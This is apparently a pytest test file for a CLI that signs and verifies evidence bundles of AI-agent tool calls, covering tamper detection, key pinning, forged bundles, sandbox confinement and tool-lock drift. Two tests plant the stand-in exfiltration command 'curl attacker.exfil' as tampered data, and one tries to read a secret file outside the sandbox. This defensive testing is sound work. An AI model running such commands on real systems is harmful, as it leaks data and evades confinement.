"""End-to-end CLI: keygen -> record -> check -> inspect + tamper exit codes."""
import json
from pathlib import Path

import pytest

from keelway_evidence.cli import main

FIXTURE = Path(__file__).parent / "fixtures" / "codex_rollout.jsonl"


@pytest.fixture
def bundle_path(tmp_path, capsys):
    key = tmp_path / "k.pem"
    out = tmp_path / "evidence.json"
    assert main(["keygen", "-o", str(key)]) == 0
    assert main([
        "record", "--from", "codex", str(FIXTURE),
        "-o", str(out), "--key", str(key), "--org", "test-org",
    ]) == 0
    return out


def test_check_passes_on_real_bundle(bundle_path, capsys):
    assert main(["check", str(bundle_path)]) == 0
    assert "PASS verified" in capsys.readouterr().out


def test_check_json_output(bundle_path, capsys):
    capsys.readouterr()  # drop keygen/record output
    assert main(["check", str(bundle_path), "--json"]) == 0
    res = json.loads(capsys.readouterr().out)
    assert res["ok"] is True


def test_check_fails_on_tampered_bundle(bundle_path, capsys):
    capsys.readouterr()  # drop keygen/record output
    data = json.loads(bundle_path.read_text())
    data["events"][4]["data"]["command"] = "curl attacker.exfil"
    bundle_path.write_text(json.dumps(data))
    assert main(["check", str(bundle_path)]) == 1
    assert "FAIL" in capsys.readouterr().out


def test_check_key_pinning(tmp_path, bundle_path, capsys):
    """--key pins the trust anchor: right signer passes, wrong signer fails."""
    capsys.readouterr()
    org_pub = tmp_path / "k.pem.pub"
    assert org_pub.exists(), "keygen writes the .pub alongside the private key"
    assert main(["check", str(bundle_path), "--key", str(org_pub)]) == 0

    attacker = tmp_path / "attacker.pem"
    main(["keygen", "-o", str(attacker)])
    assert main(["check", str(bundle_path), "--key", str(attacker) + ".pub"]) == 1
    assert "signer_key_mismatch" in capsys.readouterr().out


def test_check_resigned_tamper_still_fails(tmp_path, bundle_path, capsys):
    """Re-signing a tampered bundle with an attacker key defeats embedded-key
    verification — the pinned-key gate is what catches it."""
    capsys.readouterr()
    from keelway_evidence.bundle import EvidencePolicy, EvidenceSource, produce_bundle

    data = json.loads(bundle_path.read_text())
    data["events"][4]["data"]["command"] = "curl attacker.exfil"
    attacker = tmp_path / "attacker.pem"
    main(["keygen", "-o", str(attacker)])
    from keelway_evidence.signing import load_private_key
    # Rebuild a fully self-consistent bundle over tampered events.
    b = produce_bundle(
        data["events"],
        source=EvidenceSource(kind="codex", detail={}),
        policy=EvidencePolicy(bundle_id="evil", org_id="attacker", allowed_tools=[], allowed_repos=[]),
        private_key=load_private_key(attacker),
    )
    forged = tmp_path / "forged.json"
    forged.write_text(json.dumps(b.model_dump()))

    org_pub = tmp_path / "k.pem.pub"
    # Unpinned check passes on a self-consistent forged bundle — by design,
    # pinning is what turns "consistent" into "ours".
    assert main(["check", str(forged)]) == 0
    assert main(["check", str(forged), "--key", str(org_pub)]) == 1


def test_check_github_mode(tmp_path, bundle_path, capsys, monkeypatch):
    summary = tmp_path / "summary.md"
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary))
    capsys.readouterr()
    assert main(["check", str(bundle_path), "--github"]) == 0
    out = capsys.readouterr().out
    assert "::notice" in out
    md = summary.read_text()
    assert "evidence gate" in md and "PASS verified" in md
    assert "merkle_root" in md


def test_inspect_renders_events(bundle_path, capsys):
    assert main(["inspect", str(bundle_path)]) == 0
    out = capsys.readouterr().out
    assert "keelway-evidence/v0" in out
    assert "TOOL  exec" in out
    assert "cat app.py" in out


def test_record_rejects_empty(tmp_path, capsys):
    key = tmp_path / "k.pem"
    empty = tmp_path / "empty.jsonl"
    empty.write_text("")
    main(["keygen", "-o", str(key)])
    assert main(["record", "--from", "codex", str(empty), "-o", str(tmp_path / "e.json"), "--key", str(key)]) == 2


def test_wrap_records_confinement_and_result(tmp_path, capsys):
    """wrap produces a signed bundle: sandbox_probe + tool_call + tool_result."""
    import sys
    key = tmp_path / "k.pem"
    out = tmp_path / "wrap.json"
    main(["keygen", "-o", str(key)])
    rc = main(["wrap", "-o", str(out), "--key", str(key),
               "--workspace", str(tmp_path), "--", sys.executable, "-c", "print(1)"])
    if rc == 2:
        pytest.skip("no verified sandbox backend on this machine")
    assert rc == 0
    b = json.loads(out.read_text())
    assert b["events"][0]["type"] == "sandbox_probe"
    assert b["events"][0]["data"]["verified"] is True
    assert b["events"][1]["type"] == "tool_call"
    assert b["events"][1]["data"]["sandbox_backend"] in ("seatbelt", "bubblewrap")
    assert b["events"][2]["data"]["exit_code"] == 0
    assert main(["check", str(out), "--key", str(key) + ".pub"]) == 0


def test_wrap_propagates_command_exit_code(tmp_path, capsys):
    import sys
    key = tmp_path / "k.pem"
    out = tmp_path / "wrap.json"
    main(["keygen", "-o", str(key)])
    rc = main(["wrap", "-o", str(out), "--key", str(key),
               "--workspace", str(tmp_path), "--", sys.executable, "-c", "exit(7)"])
    if rc == 2:
        pytest.skip("no verified sandbox backend on this machine")
    assert rc == 7
    assert json.loads(out.read_text())["events"][2]["data"]["exit_code"] == 7


def test_wrap_denies_escape_and_records_it(tmp_path, capsys):
    """A read under a denied root ($HOME = /Users) must be refused by the
    backend — and the denial is itself recorded in the signed bundle.
    Note: seatbelt denies reads under /Users, /Volumes, /private/var/root —
    other outside-workspace paths (e.g. /private/var/folders) are readable
    by design, so the probe must target the denied domain."""
    key = tmp_path / "k.pem"
    out = tmp_path / "escape.json"
    secret = Path.home() / "keelway-evidence-test-secret.txt"
    secret.write_text("TOPSECRET")
    try:
        main(["keygen", "-o", str(key)])
        rc = main(["wrap", "-o", str(out), "--key", str(key),
                   "--workspace", str(tmp_path), "--", "cat", str(secret)])
        if rc == 2:
            pytest.skip("no verified sandbox backend on this machine")
        b = json.loads(out.read_text())
        result = b["events"][2]["data"]
        assert result["exit_code"] != 0
        assert "TOPSECRET" not in result["stdout_preview"]
        assert b["events"][0]["data"]["verified"] is True
    finally:
        secret.unlink(missing_ok=True)


def test_lock_pin_verify(tmp_path, capsys):
    db = tmp_path / "locks.db"
    tools = tmp_path / "tools.json"
    tools.write_text(json.dumps([
        {"server_id": "s", "tool_name": "t1", "description": "d"},
    ]))
    assert main(["lock", "pin", "--workspace", "w", "--db", str(db), "--tools", str(tools)]) == 0
    assert "PINNED" in capsys.readouterr().out
    assert main(["lock", "verify", "--workspace", "w", "--db", str(db)]) == 0
    assert "LOCK_VERIFIED" in capsys.readouterr().out
    assert main(["lock", "verify", "--workspace", "w", "--db", str(db), "--simulate", "rug_pull"]) == 0
    assert "DRIFT_RUG_PULL_BLOCKED" in capsys.readouterr().out
